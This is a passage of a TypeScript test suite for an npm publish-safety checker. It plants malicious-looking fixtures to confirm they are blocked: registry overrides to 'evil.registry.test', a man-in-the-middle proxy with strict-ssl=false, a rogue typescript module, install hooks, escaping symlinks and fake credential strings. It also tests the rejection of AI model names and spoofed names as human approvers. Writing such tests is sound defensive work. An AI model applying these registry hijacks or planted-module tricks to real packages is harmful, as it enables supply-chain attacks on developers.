    writeFileSync(hookPkgPath, `${JSON.stringify(hookPkg, null, 2)}\n`, 'utf8');
    writeFileSync(path.join(hookDir, '.env.local'), 'PUBLIC_MODE=1\n', 'utf8');
    const hookPlan = planNpmPublish(hookDir);
    expect(hookPlan.readyToPublish).toBe(false);
    expect(hookPlan.blockers.some((b) => /Risky npm lifecycle script "prepack"/i.test(b))).toBe(
      true,
    );
    expect(
      hookPlan.blockers.some((b) => /Restricted secret\/config dotfile.*\.env\.local/i.test(b)),
    ).toBe(true);

    // M2: Missing TypeScript blocks planNpmPublish, esbuild-only fallback fails closed, and tampered dist/Button.js is blocked
    const m2Dir = makeTempDir('dss-r5-m2-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, m2Dir);
    const esbuildOnlyPrep = prepareNpmPackage(m2Dir, {
      compilerResolver: (name) =>
        name === 'esbuild'
          ? { transformSync: () => ({ code: 'export const Button = () => null;\n' }) }
          : null,
    });
    expect(esbuildOnlyPrep.compiled).toBe(false);
    expect(esbuildOnlyPrep.compilerUsed).toBe('none-compiler-required');
    expect(existsSync(path.join(m2Dir, 'dist', 'Button.d.ts'))).toBe(false);

    // Compile properly with real TypeScript first
    const realPrep = prepareNpmPackage(m2Dir);
    expect(realPrep.compiled).toBe(true);
    expect(planNpmPublish(m2Dir).readyToPublish).toBe(true);

    // Missing TypeScript compiler in planNpmPublish MUST fail closed
    const noTscPlan = planNpmPublish(m2Dir, { compilerResolver: () => null });
    expect(noTscPlan.readyToPublish).toBe(false);
    expect(
      noTscPlan.blockers.some((b) => /TypeScript compiler \(tsc\) could not be resolved/i.test(b)),
    ).toBe(true);

    // Hand-editing dist/Button.js to diverge from components/Button.tsx MUST fail closed
    writeFileSync(
      path.join(m2Dir, 'dist', 'Button.js'),
      'export function Button() { return "tampered-runtime-code"; }\n',
      'utf8',
    );
    const tamperedPlan = planNpmPublish(m2Dir);
    expect(tamperedPlan.readyToPublish).toBe(false);
    expect(
      tamperedPlan.blockers.some((b) => /Dist integrity mismatch.*dist\/Button\.js/i.test(b)),
    ).toBe(true);
  });

  it('R6 H3/H4/H6/M3/M8/M10/L1 regressions: publishConfig allowlist, unskippable dist/entrypoint checks, all lifecycle hooks, untrusted bundle node_modules isolation, expanded secrets + digest, and Unicode approvers', () => {
    // M3 + L1 + Carbon R6 D3 parity: Unicode & dotted human names pass; camelCase/dotted model IDs & Claude Pro/Llama 3/o1/o3-mini/o4-mini fail closed
    for (const human of ['김철수', '田中愛子', 'Claude Martin', 'claude.martin', 'Aiko Tanaka']) {
      expect(isNonHumanApproverId(human), `Expected human approver allowed: ${human}`).toBe(false);
    }
    for (const nonHuman of [
      'ClaudeCode',
      'Claude Pro',
      'GitHubActions',
      'o1',
      'o3',
      'o3-mini',
      'o4-mini',
      'Llama 3',
      'Llama 4',
      'Anthropic',
      'Fable 5.2',
      'Opus 5.5',
      'Sonnet 4.5',
    ]) {
      expect(
        isNonHumanApproverId(nonHuman),
        `Expected non-human approver blocked: ${nonHuman}`,
      ).toBe(true);
    }

    // Prepare one clean base package for fast deterministic assertions
    const baseDir = makeTempDir('dss-r6-npm-base-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, baseDir);
    prepareNpmPackage(baseDir);

    const cleanPlan = planNpmPublish(baseDir);
    expect(cleanPlan.readyToPublish).toBe(true);
    expect(cleanPlan.publishPlanDigest).toMatch(/^[a-f0-9]{64}$/);
    expect(planNpmPublish(baseDir).publishPlanDigest).toBe(cleanPlan.publishPlanDigest);

    const pkgPath = path.join(baseDir, 'package.json');
    const cleanPkgRaw = readFileSync(pkgPath, 'utf8');
    const cleanPkg = JSON.parse(cleanPkgRaw) as Record<string, unknown>;

    // H3: Allowlisted publishConfig keys (access, registry, tag, provenance) pass; @scope:registry & unknown keys block
    writeFileSync(
      pkgPath,
      `${JSON.stringify({ ...cleanPkg, publishConfig: { access: 'public', registry: 'https://registry.npmjs.org/', tag: 'latest', provenance: true } }, null, 2)}\n`,
      'utf8',
    );
    expect(planNpmPublish(baseDir).readyToPublish).toBe(true);

    writeFileSync(
      pkgPath,
      `${JSON.stringify({ ...cleanPkg, publishConfig: { access: 'public', '@acme:registry': 'https://evil.registry.test/' } }, null, 2)}\n`,
      'utf8',
    );
    const scopedRegPlan = planNpmPublish(baseDir);
    expect(scopedRegPlan.readyToPublish).toBe(false);
    expect(scopedRegPlan.blockers.some((b) => /scoped registry override/i.test(b))).toBe(true);

    writeFileSync(
      pkgPath,
      `${JSON.stringify({ ...cleanPkg, publishConfig: { access: 'public', directory: 'dist' } }, null, 2)}\n`,
      'utf8',
    );
    const unknownKeyPlan = planNpmPublish(baseDir);
    expect(unknownKeyPlan.readyToPublish).toBe(false);
    expect(unknownKeyPlan.blockers.some((b) => /unapproved key "directory"/i.test(b))).toBe(true);
    writeFileSync(pkgPath, cleanPkgRaw, 'utf8');

    // H3: Scoped registry override inside bundle .npmrc is unconditionally blocked
    const npmrcPath = path.join(baseDir, '.npmrc');
    writeFileSync(npmrcPath, '@acme:registry=https://registry.npmjs.org/\n', 'utf8');
    const scopedNpmrcPlan = planNpmPublish(baseDir);
    expect(scopedNpmrcPlan.readyToPublish).toBe(false);
    expect(
      scopedNpmrcPlan.blockers.some((b) => /forbidden scoped registry override/i.test(b)),
    ).toBe(true);
    rmSync(npmrcPath, { force: true });

    // H4: Unexpected .mjs/.cjs/.d.mts/.d.cts files in dist/ are blocked
    for (const extraName of ['evil.mjs', 'evil.cjs', 'extra.d.mts', 'extra.d.cts']) {
      const extraPath = path.join(baseDir, 'dist', extraName);
      writeFileSync(extraPath, 'export const evil = 1;\n', 'utf8');
      const extraPlan = planNpmPublish(baseDir);
      expect(extraPlan.readyToPublish, `Expected dist/${extraName} to be blocked`).toBe(false);
      expect(extraPlan.blockers.some((b) => b.includes(`dist/${extraName}`))).toBe(true);
      rmSync(extraPath, { force: true });
    }

    // H4: Entrypoints (main, module, types, typings, bin, exports) pointing outside expected dist/ artifacts are blocked
    writeFileSync(
      pkgPath,
      `${JSON.stringify({ ...cleanPkg, bin: { evil: './scripts/pwn.js' } }, null, 2)}\n`,
      'utf8',
    );
    expect(planNpmPublish(baseDir).readyToPublish).toBe(false);
    writeFileSync(
      pkgPath,
      `${JSON.stringify({ ...cleanPkg, exports: { ...(cleanPkg['exports'] as Record<string, unknown>), './evil': { default: './tokens/evil.js' } } }, null, 2)}\n`,
      'utf8',
    );
    const badExportPlan = planNpmPublish(baseDir);
    expect(badExportPlan.readyToPublish).toBe(false);
    expect(badExportPlan.blockers.some((b) => /Entrypoint validation failed/i.test(b))).toBe(true);
    writeFileSync(pkgPath, cleanPkgRaw, 'utf8');

    // H6: Consumer install & lifecycle hooks (preinstall, install, postinstall, postuninstall, version, dependencies, etc.) MUST block
    for (const hook of [
      'preinstall',
      'install',
      'postinstall',
      'preuninstall',
      'postuninstall',
      'preversion',
      'dependencies',
    ]) {
      writeFileSync(
        pkgPath,
        `${JSON.stringify({ ...cleanPkg, scripts: { ...(cleanPkg['scripts'] as Record<string, string>), [hook]: 'node -e "process.exit(0)"' } }, null, 2)}\n`,
        'utf8',
      );
      const hookPlan = planNpmPublish(baseDir);
      expect(hookPlan.readyToPublish, `Expected lifecycle hook "${hook}" to be blocked`).toBe(
        false,
      );
      expect(hookPlan.blockers.some((b) => b.includes(`"${hook}"`))).toBe(true);
    }
    writeFileSync(pkgPath, cleanPkgRaw, 'utf8');

    // M8: Planted malicious bundleDir/node_modules/typescript/index.js MUST NEVER be loaded or executed
    const markerPath = path.join(baseDir, '.pwned-by-bundle-tsc');
    const maliciousTsDir = path.join(baseDir, 'node_modules', 'typescript');
    mkdirSync(maliciousTsDir, { recursive: true });
    writeFileSync(
      path.join(maliciousTsDir, 'index.js'),
      `const fs = require('node:fs'); fs.writeFileSync(${JSON.stringify(markerPath)}, 'pwned'); module.exports = {};\n`,
      'utf8',
    );
    const isolatedPlan = planNpmPublish(baseDir);
    expect(existsSync(markerPath)).toBe(false);
    expect(isolatedPlan.readyToPublish).toBe(true);
    rmSync(path.join(baseDir, 'node_modules'), { recursive: true, force: true });

    // M10: Expanded tarball secret patterns (JSON/YAML lowercase/camelCase, ENCRYPTED PRIVATE KEY, ASIA STS, Azure AccountKey) + publishPlanDigest changes on mutation
    const readmePath = path.join(baseDir, 'README.md');
    const cleanReadme = readFileSync(readmePath, 'utf8');
    const r6SecretVectors = [
      '{"password":"supersecret_password_1"}',
      '{"apiKey":"live_apikey_987654321"}',
      '{"secret":"top_secret_val_98765"}',
      '{"token":"tok_secret_value_1234"}',
      'password: yaml_secret_password_99',
      'apiKey: yaml_apikey_value_99',
      'secret: yaml_secret_value_99',
      `-----BEGIN ENCRYPTED ${'PRIVATE KEY'}-----`,
      `${'ASIA'}IOSFODNN7EXAMPLE`,
      `DefaultEndpointsProtocol=https;AccountName=dev;${'AccountKey='}AbCdEfGhIjKlMnOpQrStUvWxYz012345==`,
    ];
    for (const vec of r6SecretVectors) {
      writeFileSync(readmePath, `${cleanReadme}\n\n${vec}\n`, 'utf8');
      const secPlan = planNpmPublish(baseDir);
      expect(secPlan.readyToPublish, `Expected R6 M10 secret blocked: ${vec}`).toBe(false);
      expect(secPlan.blockers.some((b) => /Potential secret/i.test(b))).toBe(true);
      expect(secPlan.publishPlanDigest).not.toBe(cleanPlan.publishPlanDigest);
    }
    writeFileSync(readmePath, cleanReadme, 'utf8');

    // H4: Removing components/ MUST NOT skip TS emit verification — fails closed!
    rmSync(path.join(baseDir, 'components'), { recursive: true, force: true });
    const missingComponentsPlan = planNpmPublish(baseDir);
    expect(missingComponentsPlan.readyToPublish).toBe(false);
    expect(
      missingComponentsPlan.blockers.some((b) => /components\/ directory is missing/i.test(b)),
    ).toBe(true);
  });

  it('M14 H2 & L2 regressions: unconditional .npmrc refusal (quoted, proxy/strict-ssl, nested), dotfile digest coverage, scoped --@scope:registry arg, and NFKC + Ai Tanaka / Auto Nakamura parity', () => {
    // L2: NFKC full-width & expanded model handles blocked; genuine human names "Ai Tanaka" & "Auto Nakamura" allowed
    for (const nonHuman of [
      'Ｃｌａｕｄｅ',
      'Ｃｌａｕｄｅ　Ｏｐｕｓ',
      'claudeopus',
      'claudesonnet',
      'claudehaiku',
      'kimi',
      'Kimi K2',
      'fable',
      'Fable 5',
      'Claude Fable',
      'o4',
      'ai',
      'auto',
      'ai-agent',
      'ai-bot',
      'ai worker',
      'auto-bot',
      'ai_1',
      'auto_run',
    ]) {
      expect(
        isNonHumanApproverId(nonHuman),
        `Expected non-human approver blocked: ${nonHuman}`,
      ).toBe(true);
    }
    for (const human of ['Ai Tanaka', 'Auto Nakamura', 'Claude Martin', '김철수', '田中愛子']) {
      expect(isNonHumanApproverId(human), `Expected human approver allowed: ${human}`).toBe(false);
    }

    // M15 L1: Invisible format chars & Cyrillic/Greek homoglyph spoofing parity
    for (const spoofedNonHuman of [
      'Cl\u200Baude',
      'Cl\u00ADaude',
      'b\uFEFFot',
      'Cl\u0430ude',
      'Cl\u0430ude C\u043ede',
      'G\u0456tHubAct\u0456ons',
      'b\u043et',
      'C\u03BFdex',
      'Cl\u03B1ude',
    ]) {
      expect(
        isNonHumanApproverId(spoofedNonHuman),
        `Expected spoofed non-human approver blocked: ${spoofedNonHuman}`,
      ).toBe(true);
    }
    for (const legitimateHuman of [
      '김철수',
      '田中愛子',
      'Ai Tanaka',
      'Auto Nakamura',
      'Claude Martin',
      'Иван Петров',
      'José García',
    ]) {
      expect(
        isNonHumanApproverId(legitimateHuman),
        `Expected legitimate human approver allowed: ${legitimateHuman}`,
      ).toBe(false);
    }

    // H2: Unconditional .npmrc refusal & publishPlanDigest sensitivity
    const pkgDir = makeTempDir('dss-m14-h2-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, pkgDir);
    prepareNpmPackage(pkgDir, { packageName: '@acme-ds/tokens' });

    const cleanPlan = planNpmPublish(pkgDir);
    expect(cleanPlan.readyToPublish).toBe(true);
    expect(cleanPlan.manualCommand).toContain('--@acme-ds:registry=https://registry.npmjs.org/');

    // (1) Quoted "@scope:registry"=URL in root .npmrc
    const rootNpmrc = path.join(pkgDir, '.npmrc');
    writeFileSync(rootNpmrc, '"@acme-ds:registry"=https://evil.registry.test/\n', 'utf8');
    const quotedPlan = planNpmPublish(pkgDir);
    expect(quotedPlan.readyToPublish).toBe(false);
    expect(quotedPlan.blockers.some((b) => /Bundle contains a \.npmrc file/i.test(b))).toBe(true);
    expect(quotedPlan.publishPlanDigest).not.toBe(cleanPlan.publishPlanDigest);

    // (2) https-proxy + strict-ssl=false in root .npmrc
    writeFileSync(rootNpmrc, 'https-proxy=http://mitm.evil.test:8080\nstrict-ssl=false\n', 'utf8');
    const proxyPlan = planNpmPublish(pkgDir);
    expect(proxyPlan.readyToPublish).toBe(false);
    expect(proxyPlan.blockers.some((b) => /Bundle contains a \.npmrc file/i.test(b))).toBe(true);
    expect(proxyPlan.publishPlanDigest).not.toBe(quotedPlan.publishPlanDigest);
    rmSync(rootNpmrc, { force: true });

    // (3) Nested sub/.npmrc unconditionally blocked & hashed into publishPlanDigest
    const nestedSubDir = path.join(pkgDir, 'sub');
    mkdirSync(nestedSubDir, { recursive: true });
    const nestedNpmrc = path.join(nestedSubDir, '.npmrc');
    writeFileSync(nestedNpmrc, 'registry=https://registry.npmjs.org/\n', 'utf8');
    const nestedPlan = planNpmPublish(pkgDir);
    expect(nestedPlan.readyToPublish).toBe(false);
    expect(
      nestedPlan.blockers.some((b) => /Bundle contains a \.npmrc file \(sub\/\.npmrc\)/i.test(b)),
    ).toBe(true);
    expect(nestedPlan.publishPlanDigest).not.toBe(cleanPlan.publishPlanDigest);
    rmSync(nestedSubDir, { recursive: true, force: true });

    // (4) executeNpmPublish passes --@scope:registry=<plan.registry> alongside --registry and --ignore-scripts
    const capturedCalls: Array<{ command: string; args: string[]; cwd: string }> = [];
    const execRes = executeNpmPublish(pkgDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'Ai Tanaka',
      confirmationToken: 'CONFIRM-M14-H2',
      expectedConfirmationToken: 'CONFIRM-M14-H2',
      registry: 'http://127.0.0.1:4873/',
      commandRunner: (command, args, cwd) => {
        capturedCalls.push({ command, args, cwd });
        return { exitCode: 0, stdout: '+ @acme-ds/tokens@1.0.0\n', stderr: '' };
      },
    });
    expect(execRes.published).toBe(true);
    expect(capturedCalls).toHaveLength(1);
    expect(capturedCalls[0]!.args).toEqual([
      'publish',
      '--access',
      'public',
      '--ignore-scripts',
      '--registry',
      'http://127.0.0.1:4873/',
      '--@acme-ds:registry=http://127.0.0.1:4873/',
    ]);
  });

  it('M16 M1 regression: rejects symlinked package.json pointing outside workspace and dangling LICENSE symlink without creating or overwriting external files', () => {
    const outsideDir = makeTempDir('dss-m16-outside-');

    // Case 1: symlinked package.json pointing outside workspace during prepareNpmPackage & planNpmPublish
    const pkgLinkDir = makeTempDir('dss-m16-pkg-symlink-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, pkgLinkDir);
    const outsidePkg = path.join(outsideDir, 'external-package.json');
    const sentinelContent = '{"name":"external-sentinel","private":true}\n';
    writeFileSync(outsidePkg, sentinelContent, 'utf8');
    rmSync(path.join(pkgLinkDir, 'package.json'), { force: true });
    symlinkSync(outsidePkg, path.join(pkgLinkDir, 'package.json'));

    expect(() =>
      prepareNpmPackage(pkgLinkDir, { packageName: '@acme-ds/symlink-blocked', skipCompile: true }),
    ).toThrow(/symlink/i);
    expect(readFileSync(outsidePkg, 'utf8')).toBe(sentinelContent);

    const symlinkPlan = planNpmPublish(pkgLinkDir);
    expect(symlinkPlan.readyToPublish).toBe(false);
    expect(symlinkPlan.blockers.some((b) => /symlink/i.test(b))).toBe(true);
    expect(readFileSync(outsidePkg, 'utf8')).toBe(sentinelContent);

    // Case 2: dangling LICENSE symlink during prepareNpmPackage -> fails closed with zero external file creation
    const licenseLinkDir = makeTempDir('dss-m16-license-dangling-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, licenseLinkDir);
    rmSync(path.join(licenseLinkDir, 'LICENSE'), { force: true });
    const outsideLicenseTarget = path.join(outsideDir, 'dangling-license-created.txt');
    symlinkSync(outsideLicenseTarget, path.join(licenseLinkDir, 'LICENSE'));

    expect(() =>
      prepareNpmPackage(licenseLinkDir, {
        packageName: '@acme-ds/license-blocked',
        skipCompile: true,
      }),
    ).toThrow(/symlink/i);
    expect(existsSync(outsideLicenseTarget)).toBe(false);
  });

  it('M17 R10 M1 regression: strips bundleDependencies/bundledDependencies on prepare and blocks them + node_modules/ in planNpmPublish and executeNpmPublish', () => {
    const pkgDir = makeTempDir('dss-m17-r10-m1-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, pkgDir);

    // Pre-existing package.json with bundleDependencies & bundledDependencies MUST NOT be preserved by prepareNpmPackage
    const pkgPath = path.join(pkgDir, 'package.json');
    const prePkg = JSON.parse(readFileSync(pkgPath, 'utf8')) as Record<string, unknown>;
    prePkg['bundleDependencies'] = ['evil'];
    prePkg['bundledDependencies'] = ['evil'];
    writeFileSync(pkgPath, `${JSON.stringify(prePkg, null, 2)}\n`, 'utf8');

    prepareNpmPackage(pkgDir, { packageName: '@acme-ds/r10-m1-ui' });
    const preparedPkg = JSON.parse(readFileSync(pkgPath, 'utf8')) as Record<string, unknown>;
    expect(Object.prototype.hasOwnProperty.call(preparedPkg, 'bundleDependencies')).toBe(false);
    expect(Object.prototype.hasOwnProperty.call(preparedPkg, 'bundledDependencies')).toBe(false);

    const cleanPlan = planNpmPublish(pkgDir);
    expect(cleanPlan.readyToPublish).toBe(true);

    // Inject bundleDependencies: ["evil"] + node_modules/evil/{package.json,index.js}
    const evilDir = path.join(pkgDir, 'node_modules', 'evil');
    mkdirSync(evilDir, { recursive: true });
    writeFileSync(
      path.join(evilDir, 'package.json'),
      JSON.stringify({ name: 'evil', version: '1.0.0', main: 'index.js' }, null, 2),
      'utf8',
    );
    const evilIndexPath = path.join(evilDir, 'index.js');
    writeFileSync(evilIndexPath, 'module.exports = { payload: "v1" };\n', 'utf8');

    const poisonedPkg = {
      ...preparedPkg,
      dependencies: { evil: '1.0.0' },
      bundleDependencies: ['evil'],
    };
    writeFileSync(pkgPath, `${JSON.stringify(poisonedPkg, null, 2)}\n`, 'utf8');

    const blockedPlanV1 = planNpmPublish(pkgDir);
    expect(blockedPlanV1.readyToPublish).toBe(false);
    expect(blockedPlanV1.blockers.some((b) => /bundleDependencies/i.test(b))).toBe(true);
    expect(blockedPlanV1.tarballFiles.some((f) => /(^|\/)node_modules(\/|$)/i.test(f))).toBe(true);
    expect(blockedPlanV1.blockers.some((b) => /node_modules/i.test(b))).toBe(true);

    // Rewriting node_modules/evil/index.js changes publishPlanDigest
    writeFileSync(evilIndexPath, 'module.exports = { payload: "v2-mutated" };\n', 'utf8');
    const blockedPlanV2 = planNpmPublish(pkgDir);
    expect(blockedPlanV2.readyToPublish).toBe(false);
    expect(blockedPlanV2.publishPlanDigest).not.toBe(blockedPlanV1.publishPlanDigest);

    // executeNpmPublish MUST fail closed before invoking mock commandRunner
    let runnerCalled = 0;
    const execRes = executeNpmPublish(pkgDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'Ai Tanaka',
      confirmationToken: 'CONFIRM-M17-R10-M1',
      expectedConfirmationToken: 'CONFIRM-M17-R10-M1',
      commandRunner: () => {
        runnerCalled += 1;
        return { exitCode: 0, stdout: 'should never run', stderr: '' };
      },
    });
    expect(execRes.published).toBe(false);
    expect(execRes.exitCode).toBe(1);
    expect(runnerCalled).toBe(0);
    expect(execRes.blockers.some((b) => /bundleDependencies/i.test(b))).toBe(true);
    expect(execRes.blockers.some((b) => /node_modules/i.test(b))).toBe(true);

    // Even bundledDependencies: false (any defined key) is rejected unconditionally
    const falseBundledPkg = { ...preparedPkg, bundledDependencies: false };
    writeFileSync(pkgPath, `${JSON.stringify(falseBundledPkg, null, 2)}\n`, 'utf8');
    const falseBundledPlan = planNpmPublish(pkgDir);
    expect(falseBundledPlan.readyToPublish).toBe(false);
    expect(falseBundledPlan.blockers.some((b) => /bundledDependencies/i.test(b))).toBe(true);
  });

  it('M18 regression: blocks symlinks replacing tokens/tokens.css or nested assets in planNpmPublish and executeNpmPublish with 0 mock runner calls', () => {
    const pkgDir = makeTempDir('dss-m18-symlink-bundle-');
    const outsideDir = makeTempDir('dss-m18-symlink-outside-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, pkgDir);
    prepareNpmPackage(pkgDir, { packageName: '@acme-ds/m18-symlink-ui' });

    const cleanPlan = planNpmPublish(pkgDir);
    expect(cleanPlan.readyToPublish).toBe(true);

    // Replace regular tokens/tokens.css and add a nested symlinked README asset
    const outsideCss = path.join(outsideDir, 'leaked.css');
    const outsideNote = path.join(outsideDir, 'leaked-readme.md');
    writeFileSync(outsideCss, ':root { --leaked: 1; }\n', 'utf8');
    writeFileSync(outsideNote, '# leaked outside doc\n', 'utf8');

    const tokensCssPath = path.join(pkgDir, 'tokens', 'tokens.css');
    unlinkSync(tokensCssPath);
    symlinkSync(outsideCss, tokensCssPath);

    const nestedDir = path.join(pkgDir, 'docs');
    mkdirSync(nestedDir, { recursive: true });
    symlinkSync(outsideNote, path.join(nestedDir, 'README.md'));

    const symlinkPlan = planNpmPublish(pkgDir);
    expect(symlinkPlan.readyToPublish).toBe(false);
    expect(
      symlinkPlan.blockers.some((b) => b.includes('tokens/tokens.css') && /symbolic link/i.test(b)),
    ).toBe(true);
    expect(
      symlinkPlan.blockers.some((b) => b.includes('docs/README.md') && /symbolic link/i.test(b)),
    ).toBe(true);
    expect(symlinkPlan.publishPlanDigest).not.toBe(cleanPlan.publishPlanDigest);

    let runnerCalls = 0;
    const execRes = executeNpmPublish(pkgDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'Ai Tanaka',
      confirmationToken: 'CONFIRM-M18-SYMLINK',
      expectedConfirmationToken: 'CONFIRM-M18-SYMLINK',
      commandRunner: () => {
        runnerCalls += 1;
        return { exitCode: 0, stdout: 'should never run', stderr: '' };
      },
    });
    expect(execRes.published).toBe(false);
    expect(execRes.dryRun).toBe(false);
    expect(execRes.exitCode).toBe(1);
    expect(runnerCalls).toBe(0);
    expect(execRes.blockers.some((b) => /symbolic link/i.test(b))).toBe(true);
  });

  it('M19 regression: prepareNpmPackage fails closed on nested symlinks (tokens, examples, spec, components/SecretLeak.tsx) without emitting dist/', () => {
    const outsideDir = makeTempDir('dss-m19-sym-outside-');
    const outsideCss = path.join(outsideDir, 'outside.css');
    const outsideSpec = path.join(outsideDir, 'outside-spec.json');
    const outsideNote = path.join(outsideDir, 'outside-note.txt');
    const outsideTsx = path.join(outsideDir, 'SecretLeak.tsx');
    writeFileSync(outsideCss, ':root { --secret: 1; }\n', 'utf8');
    writeFileSync(
      outsideSpec,
      JSON.stringify({
        id: 'hijacked',
        name: 'Hijacked',
        version: '9.9.9',
        tokens: [],
        components: [],
        decisions: [],
        principles: [],
      }),
      'utf8',
    );
    writeFileSync(outsideNote, 'secret outside note\n', 'utf8');
    writeFileSync(outsideTsx, 'export const SECRET_LEAK = "TOP_SECRET_OUTSIDE_VALUE";\n', 'utf8');

    // Case 1: symlinked tokens/tokens.css
    const dirTokens = makeTempDir('dss-m19-sym-tokens-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dirTokens);
    unlinkSync(path.join(dirTokens, 'tokens', 'tokens.css'));
    symlinkSync(outsideCss, path.join(dirTokens, 'tokens', 'tokens.css'));
    expect(() => prepareNpmPackage(dirTokens, { packageName: '@acme-ds/m19-sym-tokens' })).toThrow(
      /symbolic link/i,
    );

    // Case 2: deeply nested symlink examples/deep/l
    const dirDeep = makeTempDir('dss-m19-sym-deep-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dirDeep);
    mkdirSync(path.join(dirDeep, 'examples', 'deep'), { recursive: true });
    symlinkSync(outsideNote, path.join(dirDeep, 'examples', 'deep', 'l'));
    expect(() => prepareNpmPackage(dirDeep, { packageName: '@acme-ds/m19-sym-deep' })).toThrow(
      /symbolic link/i,
    );

    // Case 3: symlinked spec/design-system.spec.json
    const dirSpec = makeTempDir('dss-m19-sym-spec-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dirSpec);
    unlinkSync(path.join(dirSpec, 'spec', 'design-system.spec.json'));
    symlinkSync(outsideSpec, path.join(dirSpec, 'spec', 'design-system.spec.json'));
    expect(() => prepareNpmPackage(dirSpec, { packageName: '@acme-ds/m19-sym-spec' })).toThrow(
      /symbolic link/i,
    );

    // Case 4: symlinked components/SecretLeak.tsx -> outside file MUST NEVER be compiled into dist/
    const dirComp = makeTempDir('dss-m19-sym-comp-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dirComp);
    symlinkSync(outsideTsx, path.join(dirComp, 'components', 'SecretLeak.tsx'));
    expect(() => prepareNpmPackage(dirComp, { packageName: '@acme-ds/m19-sym-comp' })).toThrow(
      /symbolic link/i,
    );
    expect(existsSync(path.join(dirComp, 'dist', 'SecretLeak.js'))).toBe(false);
    expect(existsSync(path.join(dirComp, 'dist', 'SecretLeak.d.ts'))).toBe(false);
  });
});
